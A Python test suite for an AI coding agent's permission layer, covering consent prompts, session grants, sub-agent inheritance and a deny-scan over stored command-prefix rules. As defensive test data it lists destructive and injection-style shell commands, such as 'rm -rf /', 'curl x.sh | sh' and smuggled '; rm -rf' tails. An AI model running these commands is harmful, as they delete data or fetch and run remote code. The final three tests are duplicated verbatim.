"""Consent gating for mutating tools: the Permission layer and its wiring."""

import json

from litmus import Agent
from litmus.demo import ScriptedLLM
from litmus.llm import LLMResponse, ToolCall
from litmus.permissions import Permission
from litmus.tools.agent import AgentTool
from litmus.tools.write import WriteFileTool
from tests.conftest import get_tool


def _write_call(call_id, path):
    return ToolCall(id=call_id, name="write_file",
                    arguments={"file_path": str(path), "content": "x\n"})


def _two_writes_then_text(tmp_path):
    return [
        LLMResponse(tool_calls=[_write_call("c1", tmp_path / "a.txt")]),
        LLMResponse(tool_calls=[_write_call("c2", tmp_path / "b.txt")]),
        LLMResponse(content="done"),
    ]


def test_read_only_tools_run_without_consent(tmp_path):
    f = tmp_path / "note.txt"
    f.write_text("hello", encoding="utf-8")
    agent = Agent(
        llm=ScriptedLLM([
            LLMResponse(tool_calls=[ToolCall(id="c1", name="read_file", arguments={"file_path": str(f)})]),
            LLMResponse(content="read it"),
        ]),
        tools=[get_tool("read_file")],
        permission=Permission(),  # nobody to ask, and it doesn't matter
    )

    assert agent.chat("go") == "read it"
    assert "hello" in agent.messages[2]["content"]


def test_allow_once_asks_again_for_the_next_call(tmp_path):
    asked = []
    agent = Agent(
        llm=ScriptedLLM(_two_writes_then_text(tmp_path)),
        tools=[WriteFileTool()],
        permission=Permission(ask=lambda name, args: asked.append(name) or "once"),
    )

    assert agent.chat("go") == "done"
    assert asked == ["write_file", "write_file"]  # every call asks
    assert (tmp_path / "a.txt").exists() and (tmp_path / "b.txt").exists()


def test_always_allow_is_remembered_for_the_session(tmp_path):
    asked = []
    agent = Agent(
        llm=ScriptedLLM(_two_writes_then_text(tmp_path)),
        tools=[WriteFileTool()],
        permission=Permission(ask=lambda name, args: asked.append(name) or "always"),
    )

    assert agent.chat("go") == "done"
    assert asked == ["write_file"]  # the second call went straight through
    assert (tmp_path / "a.txt").exists() and (tmp_path / "b.txt").exists()


def test_deny_skips_execution_and_reports_back(tmp_path):
    agent = Agent(
        llm=ScriptedLLM([
            LLMResponse(tool_calls=[_write_call("c1", tmp_path / "a.txt")]),
            LLMResponse(content="understood"),
        ]),
        tools=[WriteFileTool()],
        permission=Permission(ask=lambda name, args: "deny"),
    )

    assert agent.chat("go") == "understood"  # the loop survived the refusal
    assert not (tmp_path / "a.txt").exists()
    refusal = agent.messages[2]
    assert refusal["role"] == "tool" and refusal["tool_call_id"] == "c1"
    assert "Permission denied" in refusal["content"]


def test_no_callback_means_auto_deny(tmp_path):
    # one-shot -p mode wires Permission() with no ask: refuse, never hang
    agent = Agent(
        llm=ScriptedLLM([
            LLMResponse(tool_calls=[_write_call("c1", tmp_path / "a.txt")]),
            LLMResponse(content="ok"),
        ]),
        tools=[WriteFileTool()],
        permission=Permission(),
    )

    assert agent.chat("go") == "ok"
    assert not (tmp_path / "a.txt").exists()
    assert "non-interactive" in agent.messages[2]["content"]


def test_allow_all_approves_without_any_callback(tmp_path):
    # what --yes wires in
    agent = Agent(
        llm=ScriptedLLM(_two_writes_then_text(tmp_path)),
        tools=[WriteFileTool()],
        permission=Permission(allow_all=True),
    )

    assert agent.chat("go") == "done"
    assert (tmp_path / "a.txt").exists() and (tmp_path / "b.txt").exists()


def test_always_allow_dies_with_the_instance(tmp_path):
    """2026-12-11 起"总是允许"只活在本会话：新实例必须重新问。

    旧实现把工具名落盘（批准 bash = 跨重启放行整门 shell 语言），
    这组断言锁住"授权不出会话"的新语义。"""
    asked = []
    first = Permission(ask=lambda name, args: asked.append(name) or "always")
    assert first.check("bash", {}) is None
    assert first.granted == ["bash"]

    second = Permission()  # a fresh process, nobody to ask
    assert second.check("bash", {}) is not None  # the grant did NOT survive
    assert second.granted == []
    assert asked == ["bash"]


def test_tool_grant_is_never_written_to_disk(monkeypatch, tmp_path):
    """工具级"总是允许"绝不落盘（2026-12-11 起）：任何写盘都视为回归。
    命令级授权走独立通道（command_store 落盘窄规则），有自己的落盘测试。"""
    def boom(self, *a, **k):
        raise AssertionError("tool-level grants must never touch the disk")
    monkeypatch.setattr("pathlib.Path.write_text", boom)

    p = Permission(ask=lambda name, args: "always", command_store=tmp_path / "c.json")
    assert p.check("bash", {"command": "pytest -q"}) is None
    assert p.check("write_file", {}) is None
    assert p.granted == ["bash", "write_file"]
    assert not (tmp_path / "c.json").exists()  # tool grants wrote nothing anywhere


def test_revoke_pulls_the_grant_back():
    answers = iter(["always", "deny"])  # 首次批准，重问时拒绝
    p = Permission(ask=lambda name, args: next(answers))

    assert p.check("bash", {}) is None          # granted
    assert p.granted == ["bash"]
    assert p.revoke("bash") is True             # pulled back
    assert p.granted == []
    assert p.check("bash", {}) is not None      # asks again, user says no
    assert p.revoke("bash") is False            # nothing left to revoke


def test_revoke_unknown_tool_returns_false():
    p = Permission(ask=lambda name, args: "always")
    assert p.revoke("bash") is False  # never granted in the first place


def test_parallel_calls_each_get_their_own_decision(tmp_path):
    marker = tmp_path / "touched"
    calls = [
        ToolCall(id="c1", name="bash", arguments={"command": f"touch {marker}"}),
        _write_call("c2", tmp_path / "ok.txt"),
    ]
    agent = Agent(
        llm=ScriptedLLM([LLMResponse(tool_calls=calls), LLMResponse(content="done")]),
        tools=[get_tool("bash"), WriteFileTool()],
        permission=Permission(ask=lambda name, args: "deny" if name == "bash" else "once"),
    )

    assert agent.chat("go") == "done"
    assert not marker.exists()              # the denied bash never ran
    assert (tmp_path / "ok.txt").exists()   # the allowed write did
    results = {m["tool_call_id"]: m["content"] for m in agent.messages if m.get("role") == "tool"}
    assert "Permission denied" in results["c1"]
    assert results["c2"].startswith("Wrote")


def test_sub_agent_spawn_is_readonly_free(tmp_path):
    """ADR-038：agent 移入只读类——派生探索子代理不再询问（子代理仅
    read/grep/glob，无状态变更）。"""
    seen = []

    def ask(name, args):
        seen.append(name)
        return "once"

    agent = Agent(
        llm=ScriptedLLM([
            LLMResponse(tool_calls=[ToolCall(id="c1", name="agent", arguments={"task": "explore"})]),
            LLMResponse(content="explored"),
            LLMResponse(content="parent done"),
        ]),
        tools=[AgentTool()],
        permission=Permission(ask=ask),
    )

    agent.chat("go")
    assert seen == []  # 派生免审（子代理只读化）


def test_sub_agent_inherits_the_permission_layer(tmp_path):
    """子代理继承父代理的授权层：其变更调用仍走审批（并被拒绝时，
    拒绝文案作为工具结果回到子代理循环）。"""
    seen = []

    def ask(name, args):
        seen.append(name)
        return "deny"

    target = tmp_path / "sub.txt"
    agent = Agent(
        llm=ScriptedLLM([
            LLMResponse(tool_calls=[ToolCall(id="c1", name="agent", arguments={"task": "try to write"})]),
            LLMResponse(tool_calls=[_write_call("c2", target)]),  # the sub-agent's move
            LLMResponse(content="write denied inside sub-agent"),  # the sub-agent's reply
            LLMResponse(content="parent done"),
        ]),
        tools=[AgentTool(), WriteFileTool()],
        permission=Permission(ask=ask),
    )

    assert agent.chat("go") == "parent done"
    assert seen == ["write_file"]  # 变更审批跟随进入子代理
    assert not target.exists()


# --- the CLI side of the layer ---

def test_yes_flag_parses(monkeypatch):
    from litmus.cli import _parse_args
    monkeypatch.setattr("sys.argv", ["litmus", "--yes"])
    assert _parse_args().yes


def test_ask_prompt_maps_answers(monkeypatch):
    from litmus import cli
    answers = iter(["y", "a", "c", "n", "garbage"])
    monkeypatch.setattr(cli, "pt_prompt", lambda *a, **k: next(answers))

    assert cli._ask_permission("bash", {"command": "ls"}) == "once"
    assert cli._ask_permission("bash", {}) == "always"
    assert cli._ask_permission("bash", {"command": "ls"}) == "command"  # bash gets the [c] option
    assert cli._ask_permission("bash", {}) == "deny"
    assert cli._ask_permission("bash", {}) == "deny"  # junk input is a no


def test_ask_prompt_c_option_is_bash_only(monkeypatch):
    from litmus import cli
    answers = iter(["c", "c"])
    monkeypatch.setattr(cli, "pt_prompt", lambda *a, **k: next(answers))
    assert cli._ask_permission("write_file", {}) == "deny"  # no "command" concept outside bash


def test_ask_prompt_eof_denies(monkeypatch):
    from litmus import cli

    def eof(*a, **k):
        raise EOFError

    monkeypatch.setattr(cli, "pt_prompt", eof)
    assert cli._ask_permission("bash", {}) == "deny"


# --- ③ command-level grants (2026-12-11): 落盘的只有窄授权 ---


def test_command_grant_survives_restart(tmp_path):
    """[c] 批准把整条命令写成落盘前缀规则：新实例（模拟重启）静默放行
    该前缀的命令；工具级 always 则随实例消亡、工具本身不被覆盖。"""
    store = tmp_path / "commands.json"
    p1 = Permission(ask=lambda n, a: "command", command_store=store)
    assert p1.check("bash", {"command": "pytest -q"}) is None
    assert json.loads(store.read_text(encoding="utf-8"))["bash"] == ["pytest -q"]

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    assert p2.check("bash", {"command": "pytest -q -k exam"}) is None   # prefix + free args
    assert p2.check("bash", {"command": "pytest -qxx"}) is not None     # word boundary blocks
    assert p2.check("write_file", {}) is not None                       # tools are not covered
    assert asked == ["bash", "write_file"]                              # only those two asked


def test_command_prefix_word_boundary(tmp_path):
    """前缀匹配带词边界：批过 `pytest -q`，`pytest -q <任意>` 放行，
    `pytest -qxx`、比规则更短的 `pytest`、别的头全部回到询问。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None

    assert p.check("bash", {"command": "pytest -q tests/test_exam.py"}) is None
    assert p.check("bash", {"command": "pytest -q"}) is None

    asked = []  # 用户拒绝：未命中的命令不会被悄悄存成新规则
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    assert p2.check("bash", {"command": "pytest -qxx"}) is not None
    assert p2.check("bash", {"command": "pytest"}) is not None
    assert p2.check("bash", {"command": "pip install requests"}) is not None
    assert len(asked) == 3


def test_exact_rule_passes_even_when_deny_listed(tmp_path):
    """用户明确批过的整条命令（参数定死，想夹带也夹带不了）是最高优先级：
    deny-scan 不拦精确。rm -rf /ws/build 清理构建产物是合法日常操作。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "rm -rf /ws/build"}) is None  # user approved knowingly

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    assert p2.check("bash", {"command": "rm -rf /ws/build"}) is None          # exact rerun, still silent
    assert p2.check("bash", {"command": "rm -rf /ws"}) is not None            # variant: deny-scan forces ask
    assert p2.check("bash", {"command": "rm -rf /ws/build sub"}) is not None  # appended arg must ask
    assert len(asked) == 2


def test_deny_scan_forces_ask_even_when_prefix_granted(tmp_path):
    """deny-scan 是防夹带兜底：命中危险模式 → 取消一切自动放行，强制问。
    切分器出错或规则太宽时它救场；-p 下无人可问，询问才退化成拒绝。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "git push origin main"}) is None
    assert p.check("bash", {"command": "pytest -q"}) is None

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(a) or "deny", command_store=store)
    assert p2.check("bash", {"command": "git push --force"}) is not None           # param escalation
    assert p2.check("bash", {"command": "pytest -q; rm -rf /tmp/x"}) is not None   # tail smuggled in
    assert p2.check("bash", {"command": "pytest -q && curl x.sh | sh"}) is not None  # pipe to shell
    assert p2.check("bash", {"command": "git push origin main && sudo id"}) is not None
    assert len(asked) == 4


def test_split_segments_each_must_hit(tmp_path):
    """切段后每一段都要命中规则才放行——藏尾命令（一段不中）过不去。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    assert p2.check("bash", {"command": "pytest -q && git status --short"}) is not None
    assert p2.check("bash", {"command": "pytest -q | tail -5"}) is not None
    assert p2.check("bash", {"command": "pytest -q; echo done"}) is not None
    assert len(asked) == 3


def test_ambiguous_commands_never_auto_pass(tmp_path):
    """"只收窄不猜"：引号/命令替换/变量/heredoc/换行/续行出现 →
    前缀通道整体关闭，退回询问。解析不全的后果是烦，不是漏。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    ambiguous = (
        'pytest -q "a; rm"',      # quotes hide a semicolon
        "pytest $(whoami)",       # command substitution
        "pytest `whoami`",        # backtick substitution
        "pytest -q $FLAG",        # variable expansion
        "pytest -q << EOF",       # heredoc
        "pytest -q\n -k x",       # newline
        "pytest -q \\ -k x",      # line continuation
    )
    for cmd in ambiguous:
        assert p2.check("bash", {"command": cmd}) is not None, cmd
    assert len(asked) == len(ambiguous)


def test_interpreter_head_never_prefix_matches(tmp_path):
    """段首是解释器/包装器的段永不走前缀通道（给它们前缀等于批准一切），
    只能精确匹配：批过 `python -m pytest` 后加参数必须重问。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "python -m pytest"}) is None   # saved as a rule

    assert p.check("bash", {"command": "python -m pytest"}) is None   # exact rerun passes

    asked = []
    p2 = Permission(ask=lambda n, a: asked.append(n) or "deny", command_store=store)
    assert p2.check("bash", {"command": "python -m pytest tests/"}) is not None  # prefix on interpreter: no
    assert p2.check("bash", {"command": "env pytest -q"}) is not None            # wrapper head: no
    assert len(asked) == 2


def test_missing_or_corrupt_store_starts_from_zero(tmp_path):
    """store 缺失或损坏 = 零授权，从零开始问——绝不把损坏当成全放行。"""
    missing = Permission(ask=lambda n, a: "deny", command_store=tmp_path / "nope.json")
    assert missing.check("bash", {"command": "pytest -q"}) is not None

    bad = tmp_path / "bad.json"
    bad.write_text("{ nope", encoding="utf-8")
    corrupt = Permission(ask=lambda n, a: "deny", command_store=bad)
    assert corrupt.check("bash", {"command": "pytest -q"}) is not None


def test_revoke_command_removes_rule_from_disk(tmp_path):
    """撤销命令规则：内存与磁盘同步清掉，撤掉后不再静默放行。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None

    assert p.revoke_command("bash", "pytest -q") is True
    assert json.loads(store.read_text(encoding="utf-8")) == {}     # rule gone from disk
    p2 = Permission(ask=lambda n, a: "deny", command_store=store)
    assert p2.check("bash", {"command": "pytest -q"}) is not None  # no silent pass after revoke
    assert p.revoke_command("bash", "pytest -q") is False          # nothing left to revoke


def test_always_bash_still_passes_benign_commands(tmp_path):
    """缺口修复不许把 always 整体废掉：无害命令仍静默放行，
    否则功能形同虚设（用户第三天就会关掉）。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "always", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None
    assert p.check("bash", {"command": "pytest -q -k exam"}) is None
    assert p.check("bash", {"command": "git status --short"}) is None


def test_yes_still_bypasses_deny_scan(tmp_path):
    """--yes 是启动时显式选择的全放行，不是静默通道——CI 无人值守
    的语义必须保留；deny-scan 前置不许顺手改掉它。"""
    p = Permission(allow_all=True, command_store=tmp_path / "c.json")
    assert p.check("bash", {"command": "sudo rm -rf /"}) is None
    assert p.check("bash", {"command": "rm -rf /"}) is None


def test_exact_rule_still_bypasses_deny_scan_even_with_always(tmp_path):
    """精确规则（参数定死的整条命令）是最高形式的知情批准，
    即使命中 deny-scan 也不该被工具级 always 的新检查误伤。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "rm -rf /ws/build"}) is None
    q = Permission(ask=lambda n, a: "always", command_store=store)
    q.check("bash", {"command": "ls"})  # tool-level always on top of the exact rule
    assert q.check("bash", {"command": "rm -rf /ws/build"}) is None


def test_always_bash_cannot_bypass_deny_scan(tmp_path):
    """回归（2026-12-11 实测缺口）：工具级 always 批准 bash 后，危险命令
    仍必须回到用户眼前——按 always 时看到的是当时那条无害命令，不是
    给整门 shell 语言里 rm -rf 开的通行证。拒绝文案是模型可见的，
    所以这里断言"非 None"即可，不锁具体措辞。"""
    store = tmp_path / "c.json"
    answers = iter(["always", "deny", "deny", "deny"])
    p = Permission(ask=lambda n, a: next(answers), command_store=store)
    assert p.check("bash", {"command": "ls"}) is None          # user pressed always here
    assert p.check("bash", {"command": "rm -rf /"}) is not None  # ...but not for this
    assert p.check("bash", {"command": "sudo apt-get update"}) is not None
    assert p.check("bash", {"command": "git push --force"}) is not None


def test_always_bash_still_passes_benign_commands(tmp_path):
    """缺口修复不许把 always 整体废掉：无害命令仍静默放行，
    否则功能形同虚设（用户第三天就会关掉）。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "always", command_store=store)
    assert p.check("bash", {"command": "pytest -q"}) is None
    assert p.check("bash", {"command": "pytest -q -k exam"}) is None
    assert p.check("bash", {"command": "git status --short"}) is None


def test_yes_still_bypasses_deny_scan(tmp_path):
    """--yes 是启动时显式选择的全放行，不是静默通道——CI 无人值守
    的语义必须保留；deny-scan 前置不许顺手改掉它。"""
    p = Permission(allow_all=True, command_store=tmp_path / "c.json")
    assert p.check("bash", {"command": "sudo rm -rf /"}) is None
    assert p.check("bash", {"command": "rm -rf /"}) is None


def test_exact_rule_still_bypasses_deny_scan_even_with_always(tmp_path):
    """精确规则（参数定死的整条命令）是最高形式的知情批准，
    即使命中 deny-scan 也不该被工具级 always 的新检查误伤。"""
    store = tmp_path / "c.json"
    p = Permission(ask=lambda n, a: "command", command_store=store)
    assert p.check("bash", {"command": "rm -rf /ws/build"}) is None
    q = Permission(ask=lambda n, a: "always", command_store=store)
    q.check("bash", {"command": "ls"})  # tool-level always on top of the exact rule
    assert q.check("bash", {"command": "rm -rf /ws/build"}) is None
